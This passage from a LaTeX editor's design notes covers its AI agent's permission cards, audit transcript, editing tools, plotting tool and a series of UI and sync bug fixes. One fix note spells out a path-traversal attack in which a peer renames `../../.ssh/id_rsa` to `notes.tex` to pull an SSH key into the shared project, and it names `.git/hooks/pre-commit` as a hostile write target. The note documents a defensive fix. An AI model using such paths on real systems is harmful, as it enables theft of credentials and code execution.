The composer's own line says what changed, once, rather than leaving it to be discovered: `Waiting on your approval`, and `Waiting on your approval · yours will go next` when something is already queued behind the card. It used to print nothing there, because the box beside it was dead. (This paragraph quoted it as `Waiting on your approval, or ask something else`, which was the specification; the build says the shorter thing and says the queue separately, and the build is right, because "or ask something else" is an invitation and the state line is a statement.)

### Records collapse, questions never do

At a quiet position the transcript writes a row for every action, and at the quietest one that record is the only account of what was done, so a turn with forty tool calls produces forty `Allowed automatically` lines. That is the audit trail working and unreadable at the same time.

Consecutive records with the same tool, the same decision and the same literal text collapse into one row with a count, which is the shape `tidy` already used for repeated tool rows. The rule that matters is the other half: an *undecided* card never collapses with anything, however much it has in common with the one above it, because a card is a question and two questions are two answers the writer owes. One row with a count would be one press for both.

The resolved row also gained two states, taking it to five. `Allowed for this conversation` and `Allowed from now on` are not the same thing as each other or as `Allowed`, and the record has to be able to say which, because the last of them is the one a writer goes looking for in their settings a week later. The dots stay as they were: `--ok` for what a person allowed, `--ink-3` for what they refused, `--warn` for what nobody was asked about.

The fourth button carries the keyboard hint `C`, alongside `A`, `⇧A` and `D`, and appears under the same condition `Allow always` does, which is that there is something nameable to scope the answer to. Four buttons at the panel's 320 px minimum is why section 5's `flex-wrap` note exists, and the row was already built to give way rather than pushing `Deny` off the card.

### The editor goes to the line while the agent is writing it, not after

`handlers.onAgentEdit` already opened the file and scrolled to the changed line once an edit had landed, which is a report rather than a collaboration: the writer reads about it afterwards. The other half is knowable only at one moment, and it is not the one anybody would reach for first.

The fence knows. On the branch that approves a write inside the project it has just read the file to take the undo snapshot, so the tool arguments say what the model is matching on and the snapshot says what it will match against. A second later the file has changed and the question has no answer. So `landing_line` runs there, against that text, and a `focus` event carries the path and the line before the write happens.

It returns nothing rather than a guess wherever the answer is not certain: an `old_string` that is absent, or that occurs more than once, which `replace_all` makes an ordinary case rather than a strange one. A flash on the wrong paragraph is worse than no flash, because it sends the reader to look at something that did not change and spends the trust that the highlight means anything.

The browser side is `jump` with two things taken out rather than a second function. `steal` decides whether the dispatch carries a selection and whether the view is focused, and everything else, the clamping, the word lookup, the scroll and the two teardown timers, is shared. The highlight holds three seconds for a `focus` rather than the 700 ms a jump uses, because the write it points at has not happened yet and a flash that has faded before the text changes has pointed at nothing.

**The caret rule was too narrow and this is where that showed.** `onAgentEdit` spared the composer: it checked whether the active element was a textarea and handed focus back afterwards. So a writer typing in the *editor* had their cursor thrown across their own document by the agent's edit, which is the same bug as the one being fixed, in the surface being fixed. Neither path takes focus now, and both consult one question instead: has this person typed into the document in the last three seconds. Three seconds is a pause in typing rather than a pause in thinking, and it is deliberately not a focus check, because the caret sits in the editor for the whole time somebody is reading their own paragraph.

`busyTyping` lives in `timing.ts` rather than in the store, because it is read imperatively by whoever is about to move the view and must not cause a render: it changes on every keystroke. It counts only local changes, using the annotation the collaboration binding already sets, so a co-author typing does not pin this person's view in place.

`firstChangedLine` exists twice, once in Python and once in the browser, and the Python side briefly had it three times before that got fixed properly. The fence needs it, the stand-in needs it, the OpenAI agent needs it, and none of them may import `agent.py` to get it, because that pulls in the Claude SDK: so it lives in `nexttex/lines.py` alongside the `\end{document}` scan, which was also written twice and for the same reason. The browser's copy cannot be shared and stays, and `tests/test_agent_parity.py` asserts the same six cases against the Python one with a comment in each file naming the other.

### The preview follows too, and the anti-jump rule decides how

The machinery for this existed end to end and nothing was triggering it. `source_to_pdf` in `nexttex/synctex.py` answers where a source line ended up, `server/main.py` serves it, and `Pdf.tsx` has a `reveal` handle that already handled both view modes with the arithmetic each needs: in page mode it sets the current page and renders it, and in scroll mode it scrolls to the box's offset within its page container, less a third of the pane's height so the target lands in the upper third rather than against the edge. The only thing that called it was `Cmd/Ctrl-Enter`, which is a person saying take me there.

An agent edit gets it now, and it waits for the build. Forward search reads the `.synctex.gz` that the last build wrote, so asking the moment the edit lands answers for the document as it was before the edit. The place is held until `onCompileDone`, which is when there is something true to move to.

**Two things decide how far this goes, and they pull in opposite directions.** Section 4 records that the diagnostics drawer deliberately never opens itself, because the build fires 1.6 seconds after every pause in typing, which is very often mid-thought. Section 6's anti-jump rule says the same thing about the preview. Against that: an agent edit puts content somewhere the writer was not looking, which is exactly the case forward search exists for.

This first shipped as *agent edits only*, on the reading that the writer's own typing was the diagnostics drawer's case in the other pane. The writer asked for their own typing too, and they were right, which is worth recording as a correction rather than as a preference: the argument against it was about a page that jumps *while nothing has changed on it*, and the argument had quietly borrowed the drawer's situation, where a list of errors covers the document you are reading. The preview covers nothing. Following the caret after a build is the same act as the double-click that already goes the other way, and a writer editing chapter five while the page shows page two is looking at a stale answer rather than a useful one.

So both move it, and one rule does the work of keeping it quiet. **The move is gentle**, which is a flag on `reveal` rather than a second function: it moves the view only when the target is not already in front of the reader, and both modes need that question answered differently, page mode asking whether the page on screen is this one and scroll mode asking whether the box is inside the part of the document the reader can see. Either way the box flashes, because something did change there. That is what makes following the caret unobtrusive in the common case, which is a writer working down a page they are already looking at: nothing moves.

**Whether a build was caused by this person typing is decided when it starts, not when it lands**, and that is the one thing here that is not obvious. At the end the question has no stable answer: the build fires 1.6 seconds after a pause and takes a third of a second on a chapter, so a keystroke is recent when that lands, while a full thesis takes seventeen seconds, by which time the same test says nobody has typed. Deciding at the end would have meant the preview following a chapter build and not a thesis one, for no reason a writer could infer. At the start the answer is stable whatever the build costs.

So a rebuild the writer asked for explicitly while reading moves nothing, a collaborator's edit moves nothing, and neither does an agent edit landing while the writer is mid-sentence. There is a browser spec for the negative case as well as the positive one, because the negative one is the anti-jump rule and it is the half that would rot silently.

*Revised 8 October 2026.* The flash is the line of type the writer is on. It had been the first box SyncTeX listed for the source line, and since a writer's paragraph is one source line, that was one line of the paragraph chosen by SyncTeX's order, seldom the one being written; a footnote's line could win it too. Now the text around the caret is lined up with the page's own text, the way the double-click lines the page up with the source, and the one line that holds the caret is flashed, or every line of the paragraph when the page's text does not agree. A caret on a blank line, a `\label` or an `\end{equation}` flashes the nearest line that sets something, and a caret in the preamble flashes nothing, because nothing on the page is that line's. The look of the mark is unchanged.

### Select a paragraph and say what to do with it

The selection already reached the store undebounced, already travelled with the question, and the composer already showed a chip saying which lines went with it. Two things were missing, and one of them is not an interface problem at all.

The interface half is a row of verbs over a non-empty selection: **Reword**, **Shorten**, **Expand**, **Ask**. Placed from the document rather than from the pointer, so a selection made with the keyboard gets one too, and above the first selected line rather than below it, because below is where the rest of the paragraph is.

It seeds the composer and does not send. Section 5 settled that rule for the `Fix` button on a diagnostic, and gave the reason: the user always presses Enter on their own message. The argument is stronger here rather than weaker, because rewording forty lines of a chapter is a larger act than fixing one error, and because the second half of the instruction is usually the part that matters. Reword this, *and keep the citation*. The seeded text is a sentence rather than a command word for exactly that reason: it is a first draft of the question, and the writer finishes it.

Four verbs, and the two that are absent are the decision. There is no **Improve**, which says nothing about what will change and produces the diff nobody can review. There is no **Cite**, because section 17's rule is that a citation is never composed, and a verb that looks like it produces one is a promise this app does not make.

A selection has to be worth acting on before the row appears. A double-click on a single word happens constantly while reading, and a control appearing over it every time would be the diagnostics drawer's mistake in a third pane, so the row wants a dozen characters before it draws. It is fetched on that first selection rather than before anything draws, like every other surface in this app that sits behind a gesture.

### The other half was a tool, not a control

"Reword this paragraph" used to reach the model as text and come back as an `Edit` carrying an `old_string` the model had reconstructed from what it was shown. That is fragile in general and specifically fragile here: this project's own writing rule is that one paragraph is one line however long, so the string being reproduced exactly is often several hundred characters, and a stray `%` or an unusual macro breaks it. Worse than breaking, it can match the wrong occurrence in a chapter that repeats a phrase.

`replace_range` takes the path, a first and last line, the replacement, and the text the model was shown. The last of those is the check that matters and it is the one thing this tool has that `Edit` does not need: a turn can spend half a minute thinking while the writer keeps typing, and an edit that silently overwrote what they typed in that window would be the one real harm this feature could do. It is refused instead, with a sentence saying why.

It goes through the same `apply_edit` path as every other in-process tool, so the edit is confined to the project, versioned, folded into the shared document, shown as a chip with its diff, and undoable. It refuses a control file for the same reason `insert_figure` refuses a path outside the project: these tools are waved past the fence precisely because each one promises to stay inside the writing, so the promise is where the test goes.

The OpenAI agent got the same tool, because its `edit_file` is a find-and-replace with the same weakness, and adding a second write tool there finally split the edit event and the fallback write out of `_write` into one `_save` that both use.

### A figure from a dataset, and why the first attempt has to look right

The tool takes a script rather than a chart description, and everything else follows from that. A description-shaped tool can draw a bar chart and cannot draw the figure a paper needs; a script can do anything, and it is also the thing a reader can check, re-run and change next year when a referee asks for the same plot on a log axis. So the script is written into the project's own `scripts/` directory through the same path a chapter takes, which means it gets a version, a chip and a place in the writer's history: it is source they will read, not a temporary file.

**This is the one tool of ours that the fence has to ask about, and it breaks a sentence that was previously true.** The comment above `_ALWAYS_OK` says NextTex's own tools are allowed by construction because none of them can reach the shell or a path outside the project, so a card for one would be a card for nothing, and a card for nothing teaches the writer to click Allow without reading. A tool that runs Python the model wrote can start a subprocess, open a socket and write anywhere the server's user can write: it has strictly more reach than `Bash`. Routing it around the fence would put the app's one real fence behind the one tool whose purpose is to run arbitrary code. So it is fenced like a shell call, asked about at the first position with the script itself as the card's literal text, and silent at the other two. One card per plot is not the hundreds this rework exists to remove, and the comment above `_ALWAYS_OK` now names its own exception rather than leaving the next reader to find the hole.

The run itself is `sys.executable` and nothing else, with no shell on the path, which is deliberate and worth a sentence: it is the virtual environment `requirements.txt` installed matplotlib into, so there is no `PATH` search and no guessing between a system 3.9 and the venv, and the answer does not depend on the writer's shell. `MPLBACKEND=Agg` and no `DISPLAY` is the whole answer to a script trying to open a window: with it set, `show()` is a no-op rather than a wait on an event loop that will never arrive. Output is clipped at 64 kB per stream for the reason section 27 exists. And the run is verified rather than trusted: the output must exist and be newer than the run's start, because a script that exits zero having written nothing is the common failure and reporting it as a success sends the model on to insert a figure that is not there.

### What "publication quality" actually means, and the thing that decides it

The baseline is two files, `scripts/plotstyle.mplstyle` and `scripts/figure.py`, copied into the project the first time it plots and never overwritten afterwards. In the project rather than inside NextTex, because a baseline the writer cannot open is a baseline they cannot argue with, and because their edit to it has to survive the next plot.

Most of what is in them is ordinary good practice: a serif face so the labels match the document rather than the software, two hairline spines instead of a box, ticks pointing in with minors on, no grid, a colour-blind-safe cycle that also separates in greyscale because a referee may print it, a frameless legend, no title because a paper's figure is captioned, and `pdf.fonttype: 42` so the text is not a Type 3 subset that several publishers refuse.

**One decision matters more than all of those together, and it is not a style setting.** A figure must be *drawn* at the width it will be *printed* at and included with no scaling. Then a 10 pt label in the script is a 10 pt label on the page, the same size as the caption under it. Matplotlib's default figure is 6.4 inches wide, and including that at `0.8\linewidth` shrinks every label to about 5 pt, which is the single reason default figures are unreadable. Drawing a 3.4 inch column figure and including it at a one-column article's full text width makes the same mistake in the other direction, and the axis label comes out larger than the body text.

That is why `figure()` takes a width by name and defaults to the text width, and why `\linewidth` rather than `insert_figure`'s usual `0.8\linewidth` is what the model is told to insert these at. It is also why `savefig.bbox: tight` is deliberately *not* set, against matplotlib's usual advice: tight bbox crops the output to the ink, so the saved figure is no longer the width it was drawn at, and the guarantee quietly stops holding. `constrained_layout` already fits the labels inside the figure, which is what tight bbox is normally compensating for, so with it on the saved width is exactly the width asked for.

**All four of those were found by looking, not by reasoning.** The first render came out with the axis label larger than the caption, which the arithmetic above predicts and which no test would have caught. The second came out too small, and the cause turned out to be the ad-hoc test document rather than the figure: an `article` with no `geometry` has a 4.8 inch text block, and NextTex's own template loads `geometry` with one-inch margins and gives 6.52. Measuring `\showthe\textwidth` against the figure's media box settled it: 469.8 pt against 468, and the label measured at exactly 10 pt on the built page. The style sheet's own claim is now a measurement rather than an intention.

Pointing at the dataset is a file-tree item, `Plot this`, offered on the extensions data actually arrives in and on nothing else, because an item that explains itself by failing is worse than no item. It seeds the composer rather than sending, like the selection verbs one pane over and for the same reason.

### The agent screen had no way off it, and the control to reach it was hidden

Reported by the writer during this run, and it is two bugs that look like one.

The screen that chooses a provider did have a Back button, and it was withheld unless `projectId` or a non-empty project list was truthy. That test was standing in for the real question, which is whether the screen was *opened* or *shown*: it is shown at boot when no agent has been chosen, where there is genuinely nowhere to go, and opened from the settings sheet or the project list at any other time. An install that chose no agent at setup, opened its empty project list, and clicked to set one up satisfied neither half of that condition, so it got no way back and the only exit was choosing a provider. The two cases are told apart exactly now, by a flag the opener sets.

Escape does the same thing, one level at a time: out of the provider you were part-way through setting up, then off the screen. That is what Escape means everywhere else here, and section 19 records the rail's own version of the same rule.

The outer control also said `Back`, and so did the button inside each provider's panel, which goes up one level rather than out. Two controls with the same word meaning two different things is its own bug, so the outer one is `Close` and says on the screen that closing leaves things as they are, since somebody may be here only to look.

The second half is that the way *in* was a text link under the strapline, shown only when the provider was `none`. So somebody using one provider who wanted the other had to know it was inside the settings sheet. It is a control in the projects header now, in the cog's own chrome so the three read as a set, present whatever the provider is, and it names the agent rather than only saying there is one, because that is the question somebody opening it has.

The glyph is a nib, and deliberately not the current provider's mark. The floating agent button wears that mark and opens the panel of the agent you have; this control changes which agent you have, and one wearing Claude's mark that takes you to a screen offering ChatGPT and nothing is wearing the wrong thing.

### An image handed over rather than described

A writer looking at a referee's marked-up page, a screenshot of a table that has come out wrong, or a figure from somebody else's paper wants to hand it over. Describing a visual problem in prose is the tax this removes, and it is a large one.

Three ways in, in the order people will use them. Pasting, because a screenshot arrives on the clipboard as a file on all three platforms, so that is the whole of it: no dialog and no permission. Dropping on the panel. And a control under the composer, because neither of those is how everybody works and because a control is also the only thing that says the feature exists at all.

A paste that is text and a drop that is a `.bib` file fall through to the browser's own handling rather than being refused with a message about a thing the writer was not trying to do. What the agent cannot look at is refused by the route, which is where the short list of what it can look at lives, and an image too large for the model is refused with the number rather than attempted: the upload path allows 256 MB, which is right for a dataset and wrong here, because the model has its own limit and a 20 MB screenshot is a failed turn rather than a slow one.

**The chips have a thumbnail, and that is the part worth arguing for.** A filename is not enough: an image attached by accident to a question about something else is worse than no attachment, and seeing it is the only way to notice. They sit above the composer beside the selection chip, which is the same idea in the same place, and they go when the question goes.

The question itself reads as what was typed. The paths are named to the model in the same preamble the selection uses, and `turn_start` does not carry that preamble, so the conversation on screen is not a sentence with a list of file paths stapled to it. The chips are what say an image went with it, which is what a person looking at the transcript afterwards actually wants to know.

Where the bytes live is decided by section 27 rather than by preference, and it is recorded in `docs/architecture.md` with the rest of the mechanics.

### Three small things, and one deliberately left out

**Escape stops a turn.** Stop is the writer's one escape hatch from a turn that is doing the wrong thing, and it was a `t-micro` text button in a 32 px header that can be folded away entirely. Escape is where a hand already goes when something should stop, and Escape in the agent panel already meant something: it closed the panel. So it stops first and closes second, and not both, because pressing it once should not also hide the transcript of what the turn had got to before it was stopped, which is the thing the writer is about to read. The key is named on the button's own tooltip rather than only in the README's table, because a shortcut nobody knows about is not one.

**The turn has its own age, beside the age of what it is doing.** Those are very different numbers on a long turn: a writer wants to know a turn is two minutes old, not that its current tool call is four seconds old. Parenthesised, so the pair reads as one thing rather than as two counters competing, and on the interval that was already running.

**A figure whose filename has a space in it is flagged rather than refused.** `\includegraphics{a b.pdf}` sends TeX looking for `a` and then complaining that `b.pdf` has an unknown extension, which names neither the file nor the problem: it is a puzzle rather than a message, and it arrives a build later than the mistake. The write is not refused, because the file does exist and refusing would be worse than saying so, and the model is told so it can rename it.

**The Sections panel did not get the selection verbs, and that is a decision.** The plan for this run said the verbs belonged on a section in the rail as well as on a selection in the editor, on the grounds that the outline already knows the range. It is convenience rather than capability: selecting the section in the editor already produces the verbs, so a second entry point buys a shorter route to something already reachable, and it costs a hover control on every row of a panel that can hold forty of them. Left out, and written down rather than quietly dropped.

### The em dashes the app was shipping in its own voice

`nexttex/writing.py` opens with two rules stated as absolutes, and the first is that there is never an em dash, in the document or in what the agent says to the user. The app was breaking it in its own voice in about three hundred and eighty places: forty-eight in the interface, twenty-five in the Python, and the rest in these documents, this one worst of all.

That was not an oversight so much as a reading. The rule looked like it governed prose written *into* somebody's project, and the evidence for the narrow reading was that the repository's own markdown was full of them. The evidence was the thing to fix.

The interface strings and the Python went by hand, because each one wants a different repair: a comma where the dash was parenthetical, a colon where what followed was an explanation, a full stop where it was joining two sentences that wanted to be two. Three hundred and forty-eight in the documents went through a rule and then a read: a parenthetical pair became a pair of commas, an elaboration with its own internal punctuation became a colon, everything else became a comma, and the two patterns that came out wrong, a label in a table cell and a label at the head of a list item, were put back as colons because a comma there reads as a list of two things where the original read as a definition.

Two characters stayed and both are the same exception. `–` is now the "no value yet" glyph in the page counter and the file name in the status strip, where a word would reflow a strip that must not reflow; it is a different character and the rule bans the em dash itself. And the em dash inside `tests/test_explain.py` is a TeX error message *about* a stray em dash, where the character is the subject rather than the punctuation.

The test that held the README to this now holds the whole repository, which it could not before, and three files are exempt for the reason above. That is the part worth keeping: the backlog is gone, and the thing that let it accumulate was that nothing looked.

### The palette section disagreed with the stylesheet, and nothing could notice

This document's own preamble says that when it and the implementation disagree, that is a bug in one of them and the thing to do is decide which. Its palette section disagreed with `frontend/src/styles.css` for weeks: a commit updated the table and missed the prose two paragraphs below, so the document said the pen was `#74408E` when the stylesheet said `#6F2998`, and said the dark surround was `#141715` when that is the light theme's ink.

The prose is corrected, and there is a test now, because nothing could have noticed. Not a check that every colour named here is in the stylesheet, since this section legitimately names colours that are somebody else's: NexusQC's accent, and the indigo this app is explicitly not. The narrower rule is the one that actually broke, which is that a colour presented as *ours* has to be one the stylesheet sets.

### What round two found, which was five things and none of them in a test

The suite was green, the browser tier was green, and then the interface was photographed at both themes and read against the sections above. Five things, written down before any of them were fixed, because a list fixed as it is found is a list that stops at the first hard item.

**The welcome message described a fence that no longer exists.** It promised, in the agent's own voice, that a shell command or a file outside the project would be asked about first. That is true at the first position and false at the other two, and it is the first thing a new reader sees. It names the control now rather than the behaviour, which is both accurate and more useful, since somebody reading it for the first time may not know the control is there.

**The turn's plan came back as protocol noise.** The panel draws it live and does not record it, but the *transcript* recorded the `TodoWrite` call like any other tool, so a reload replayed a row called `TodoWrite`, twice, collapsed with a count. The live path and the replayed path disagreed about what kind of thing this was. Nothing in a test could have caught that, because both halves were behaving exactly as written.

**A comma before a monospaced run has less air than the dash it replaced.** The resolved-permission row read `Denied` and then a URL with almost nothing between them: the em dash sweep had turned a wide separator into a narrow one in a row that is mostly separator. It is a space now, which is the status strip's own rule for its segments, and the right answer all along.

**The composer said the same thing twice while a card waited**, once in the placeholder and once in the line beneath, and the line was long enough to truncate at the panel's own width. The placeholder carries the invitation and the line carries the state, and neither repeats the other.

**The plan scrolled out of view.** Revised in place, it stayed where it first appeared, so a turn with any output at all pushed it off the top and the panel was carrying a list of what it intended to do somewhere the reader could not see, which is the opposite of the point. A revised plan is new information and now goes where all the other new information goes, keeping its id so the row is reused rather than replaced.

### One thing looking found and left alone

The verb row over a selection takes the editor's palette rather than the furniture's, so in the light theme it is a light card on a lit page. Section 23 says every floating card takes the dark palette while the theme is light, and by the letter of that this is a deviation.

It is deliberate, and the precedent is already in the build: the spelling menu is the only other thing that floats *inside* the editor pane, and it is light there too. The rule in section 23 is about the furniture, and the argument under it is that the page must stay the brightest object on screen. A dark card dropped on a lit page does not serve that argument, it reads as a hole punched in the page, which is the same complaint section 23 makes about the dark theme's PDF needing a shadow. So the rule holds for everything floating over the chrome, and the two things that float over the page follow the page.

Reversed in §32, at the writer's request: on a white page the light card was the hole, and the two are furniture now.

### The worst thing in the run, found by reading the record rather than testing it

The plan for this work said, under verification, that somebody should read `.nexttex/transcript.jsonl` by hand after a session at the quietest position, because that file is the audit trail, it is what the whole case for a position with no cards rests on, and nothing asserted that it read as a coherent account of anything.

It did not. Every action the agent had taken without being asked came back, after a reload, reading `Denied`.

The mechanism is small and the consequence is not. A decision normally arrives *after* the card, through `note_decision`, when the browser answers one. Nobody answers an automatic approval, or one covered by a rule they set earlier, so nothing ever wrote a decision down for those: the event carried one and the transcript's permission branch did not keep it. On replay the panel then found a card with no decision, and it marks those refused, on reasoning that is correct in the case it was written for, which is a card still open when the window closed and which can never be answered now.

So the record of a fully automatic session said the writer had refused things that had actually happened to their document. Section 5 states the rule this broke in as many words: an action nobody was asked about is not the same as one the writer allowed, and the record must not read as though it were. This was worse than that, because it read as the opposite of both.

Two things are worth keeping from it. The first is that the manual read was in the plan because no test could be written for "does this read as an account", and the thing it found was not subtle prose but a straightforward inversion of fact that four hundred green tests walked past, because both halves of it were behaving exactly as written. The second is that the check is a test now, and it prints the account as well as asserting it, so the next person changing the transcript can see what a reader would see rather than only whether the keys are present.

## 29. A value set once and never set back

Reported by the writer: the project list finds an update, you press Not now, and from then on Check for updates does nothing at all. Their second sentence is the one that made this a section rather than a fix. "Seems there may be more things like that broken on the projects screen."

There were seven, and they are all the same bug wearing different clothes. Something is written down once, at the moment it is first true, and there is no path back. A dismissal that outlives the question it answered. An answer read on mount that nothing revises. An error with no one to clear it. A flag raised at the start of a job that only one of the job's four endings lowers. None of these is a mistake in the ordinary sense: every one is a correct line of code that was right about the case its author had in mind and silent about the others.

`18cc6af` was the same family, a fortnight earlier, and that is the interesting part. The screen that chose an agent withheld its way out on a condition that was true in the case its author was thinking of and false in the one that mattered.

### What the update footer had got wrong

The dismissal was tested in the render rather than in the check. `check(asked)` carries a flag saying whether a human asked, which four lines in decides whether a failed check reports itself or stays quiet, and then throws the flag away. So by the time the answer reached the screen, a result the writer had pressed a button for and a result nobody asked for were indistinguishable, and the dismissal silenced both. The request went out, the server answered past its own cache, and the answer was discarded on the way to the page. The key is `head:behind`, which moves only when upstream gains a commit, so on a quiet upstream the update was unreachable from the interface for good.

The fix is to read the dismissal the same way the failure path already reads it. But the more useful half is what the dismissed state now says. It used to leave a bare `Check for updates`, which is exactly what an install that has never checked shows: the screen knew an update was waiting and had no way to say so. An update put off until a quieter afternoon has to leave something to come back to, so it reads *"An update is waiting."* with `Show it` beside it, in the grey line the docs-only case already uses. `Not now` keeps the report rather than discarding it, which is what lets that line exist at all.

### A callback prop is a promise the second caller does not make

The access card told the thing that opened it when a password had been saved, through a prop. There are two places that open it, the nudge at the foot of the project list and the settings row behind the cog, and only the first passed the callback. So setting a password from the cog left the warn-barred line three inches below still reading "This install has no password", for the rest of the visit, because the nudge had read the answer once on mount and the only thing that revised it was a message it was no longer being sent.

The comment beside that prop says, in as many words, that it exists to stop the screen contradicting itself. It did stop it, at one of the two places it could.

It is an event now, the same shape as `APPEARANCE_CHANGED`, and for the same reason that one is an event: the thing which needs to know is not the thing that opened this. A prop reaches whoever passes it and a third mount point later cannot forget to.

### An error is not a state, it is a message, and messages end

Three of the seven were errors that outlived their cause, and the worst was not the lingering itself. The access card draws `error ? … : said ? … : null`, and only one of its three actions cleared `error`. So one failed name save meant every later action in that card succeeded in silence behind a red line saying something had failed, with a screen reader announcing the stale error and nothing else. A message that persists does not merely linger; it takes the channel with it.

The project list has the same shape without the masking: one string, five writers, two clearers, so a PDF that would not typeset left its complaint under whichever tab the writer moved to next. `store.ts` has a notice list built for exactly this, and `notices.test.ts` opens by describing the regression in its own words, but the region that draws notices is mounted after the early return that shows the project list, so from that screen it does not exist. Moving it there would be worse: a floating toast over a list of projects is further from where somebody who just pressed something is looking than a line under the form. So this one stays a line, and the line is cleared when the thing that caused it succeeds.

### A busy flag needs as many ways down as the job has endings

The Claude install panel hides both of its other branches while installing, so the whole screen is one log with no Back and no Cancel. That is fine as long as the flag always comes back down, and it was lowered by one thing, a `done` frame, where the job had three other endings: the server answering that the CLI was already there and starting nothing, the stream dropping, and the stream ending without that frame. All three left a screen with no way off it but Escape, which nothing on it mentions.

The rule this suggests is worth stating generally, because the same shape is in the update footer's restart poll: **count the ways a thing can end, not the way it is meant to end.** The login flow directly beneath this one has had a Cancel from the beginning, which is the same observation made by whoever wrote it.

### Two that were reached through an error path

The restart poll learns which process it is watching before waiting for a different one to answer. That ask fails exactly when the server is mid-restart, which is the reason a tab is joining a running update in the first place, and the fallback was an empty baseline that the first answer filled in. The first answer is from the new process, so the comparison could never fire and the reader was told a minute later to restart a server that had come back long ago, which is precisely the failure that code was written to prevent, reached through its own error case.

And a button on the failed-update card read "Hide the log" and was wired to a function with no body. Not a latch, but the same lesson from the other side: it was written for the branch where the log is always shown, and the control it shares with the other branch went on drawing itself.

### What the sweep is worth, and what it is not

Seven found, three deliberately left, each with the reason in `TRACKER.md`. The three left are all cases where the symptom is real and the fix asks a larger question than the symptom is worth: what `state.error` means now that a notice list sits beside it, whether a sign-in error should survive a move between panels, and whether a warning somebody has put away for good should have a way back that is not the settings sheet.

What is worth noticing about the whole list is that not one of them could have been found by a test. Every single one is a correct line of code doing exactly what it says, in a case its author did not have in front of them, and the tests that cover these paths were green throughout and are still green. They were found by asking one question of a screen, over and over: what sets this back.

## 30. Fixing what the September review found

The September 2026 review recorded 126 findings and fixed none of them,
deliberately: a list fixed as it is found stops at the first hard item. The
fix run that followed took every one of them, plus two the Windows laptop
found while it ran, and its review file was deleted at the close: the commit
log is the record, and each subsection below names what changed rather than
the number it was filed under. Of the 128, 125 were fixed, two were deferred
with their measurements and one was amended with its third part deferred, all
three in `TRACKER.md` with their reasons. This section is what the fixing
changed, one subsection per idea rather than one per record, since the point
of the review's mechanism grouping was that several records are one idea in
different clothes.

### Undo belongs to the writer's own keyboard, and to nothing else

Six presses of Ctrl+Z emptied a file, on disk, for everyone in the share, on a
file nobody had typed in. It is the worst thing the review found and the
mechanism is worth stating plainly, because it is one of two undo stacks
quietly taking work that was not offered to it.

A buffer is built from `opened.text.toString()` before that file's socket has
synced. For a file nobody else has open, the document at that moment is empty,
and the whole chapter arrives afterwards in one transaction from the socket. A
transaction is undoable unless it says otherwise, so that chapter sat on
CodeMirror's undo stack as though the writer had typed it, and undo wrote the
emptied buffer straight back into the shared document, which is to say to disk
and to every other browser.

`collab.ts` had built the right thing and never reached it. `yCollab` is given
a scoped `Y.UndoManager` that tracks only the local sync origin, and it
installs the manager and a `beforeinput` handler for it, and binds no keys.
`yUndoManagerKeymap` is exported by the same package and was imported nowhere.
So Ctrl+Z was taken by `historyKeymap` before the browser ever raised a
`historyUndo` input event, and the scoped manager was inert.

Both halves had to move. The keymap is now bound beside `yCollab`, and
`history()` and `historyKeymap` have come out of `base()` in
`editor-setup.ts`, which the live editor and the read-only panes share. They
live in `withHistory()` now, which only `viewExtensions()` takes: a version
being read and the fallback pane a file gets when it could not be connected
have no shared document behind them, cannot be edited, and should still answer
the key rather than hand it to the browser.

The rule this leaves is one sentence. **A pane with a shared document behind
it has exactly one undo stack, the scoped one, and a pane without one has
CodeMirror's.** Adding an extension to `base()` that touches history puts them
both in the same editor again.

Two tests hold it. `frontend/src/panes/editor-undo.test.ts` builds a live
editor over a real `Y.Doc`, lets the document arrive with a socket-shaped
origin, and presses the key through `runScopeHandlers`, so it is the binding
being tested and not the command. `e2e/specs/undo.spec.ts` does it in a
browser and reads the disk afterwards, which is what was actually being lost.

### A path from somebody else is fenced everywhere it is used, not everywhere it is written

The second blocker. `resolve_for_write` refuses a path that leaves the project
and a path inside `.git`, `.nexttex` or `.claude`, and every write of a shared
file went through it. A rename did not, because a rename has two paths and
only one of them is a write.

`settle_paths` records what a record says its path is the first time it sees
that file, as the baseline the next change is measured against. That went in
unfenced. `_rename_locally` then built its source as `root / was` and its
target through the fence. So the escape ran inwards: name a file
`../../.ssh/id_rsa`, wait, rename it to `notes.tex`, and the file is carried
off the machine's own disk into the project, where the manifest offers it to
everybody in the share. The target being fenced was what made it useful.

The rule is the one the projection already followed and the rename had drifted
from: **a path proposed by the other end is put through the fence at the point
it is used, not at the point it is written down.** A baseline is a source path
later on, so it is fenced when it is recorded; a source is fenced when it is
used; the target keeps the fence it already had.

Two things beside it, both in the same function and the same family.

A local file that a peer's rename displaces used to be moved to
`chapter (was here).tex` inside a suppressed `OSError`. The manifest is the
authority on what a file is called and the local file does have to step aside,
but the writer's work went sideways in silence, under a name they did not
choose, with nothing on any screen saying it had happened. It goes to the
trash now. The trash is restorable, it is a panel somebody can look at, and
removing the file is a change the watcher announces like any other, so all
three of the things that were missing come with it.

And the refusal a write gets was latched on the file id rather than on the
path. Not retrying the same path is right: a record naming
`.git/hooks/pre-commit` will name it just as much next time. But the path is a
field the other end can change, and once an id was in that set nothing took it
out, so a file pointed somewhere ordinary afterwards stayed unwritable for the
rest of the session. It is a map from id to the path that was refused.

### Absence and failure are not the same thing, and neither is "not yet"

The largest family the review found, and the one a writer actually meets,
because every instance of it puts a false sentence on the screen. One signal
is being read as one meaning when it carries several.

**The preview told writers their document was empty.** The PDF route raises
404 whenever `build/main.pdf` is not on disk, and pdflatex writes no PDF for a
document with nothing in it, so three different pieces of news arrive as one
status code: no build has ever finished, one is running right now, and one
finished and produced no pages. Only the third is an empty document. For the
whole of a project's first build, which is several seconds and is the first
thing anybody sees, the pane said "Nothing has been typeset yet. An empty
document produces no pages." That is a statement about the writer's own work,
it is false, and it sends them looking for a fault in a document that is fine.
The Windows laptop met it as the first thing a joining writer sees, with the
build log already on disk beside it.

The store had the answer all along. `builds[document]` carries `compiling`,
and a `result` that stays null until a `compile_done` has landed for that
document. `absenceFrom` takes both now and answers four states rather than
two: **Typesetting** while a build is running, **Not built yet** when none
has finished, **Nothing has been typeset yet** only for a build that finished
and made no pages, and the unreachable screen for everything else.

A fifth answer came later, from a writing session's log. The engine rewrites
the PDF in place, and a fetch that arrived while a build was writing it came
back short, which the pane showed as the unreachable screen over a document
that was fine. The route now answers 503 for that instant, and the pane
treats it as what it is: a build in flight. A page already on screen stays
on screen, since the build's own completion fetches again; with no page yet,
the pane says **Typesetting**, which is true.

**The strip said Ready through that same build**, which is the other half and
has a different cause. `compile_start` is news, and the broadcaster keeps no
backlog, so a browser hears it only if it was subscribed at that instant.
Opening a project builds it: `connect()` constructs an `EventSource`, which
returns before the connection exists, and the compile request goes out a few
